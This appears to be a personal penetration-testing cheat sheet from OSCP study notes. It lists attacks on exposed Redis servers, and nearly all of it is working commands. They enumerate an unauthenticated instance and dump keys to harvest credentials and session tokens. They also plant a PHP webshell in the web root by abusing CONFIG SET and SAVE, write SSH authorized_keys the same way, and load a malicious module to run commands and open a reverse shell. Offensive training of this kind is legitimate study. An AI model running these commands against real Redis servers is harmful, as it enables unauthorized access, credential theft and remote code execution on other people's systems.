# Redis Attacks

## Overview

| # | Attack | Needs | Result |
|---|--------|-------|--------|
| 1 | Unauthenticated access | no `requirepass` | full control of the instance |
| 2 | Keys with credentials | readable keys | creds, sessions, URLs |
| 3 | File write → SSH key / cron / webshell | writable `dir` | login / code execution |
| 4 | Module load → RCE | `MODULE LOAD` allowed | command execution |

## 1. Unauthenticated access

```shell
redis-cli -h <ip>
INFO
CONFIG GET *
KEYS *
```

## 2. Keys with credentials

```shell
KEYS *
GET <key>
TYPE <key>
```

> Look for passwords, session tokens, URLs with embedded creds, and application config.

## 3. File write → SSH key / cron / webshell

Requires a writable `dir` and a known `dbfilename`.

```shell
CONFIG SET dir /var/www/html
CONFIG SET dbfilename shell.php
SET x "<?php system($_GET['c']); ?>"
SAVE
```

> For `authorized_keys`, write the public key as the value and set `dir` to `/home/<user>/.ssh`.

## 4. Module load → RCE

If `MODULE LOAD` is allowed, load a malicious module that registers commands.

```shell
MODULE LOAD /var/ftp/pub/exp.so
system.exec <cmd>
system.rev <ip> 80
```

> The module must already be on the target (FTP share, upload, etc.). See [[OSCP/Proving Grounds/Linux/Sybaris/Redis 6379|Redis 6379]].

## Related

- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/6379 Redis/Redis|Redis]] — main note
- [[OSCP/TTP/🧩 Pre-exploitation/Password Attacks/Index|Index]]
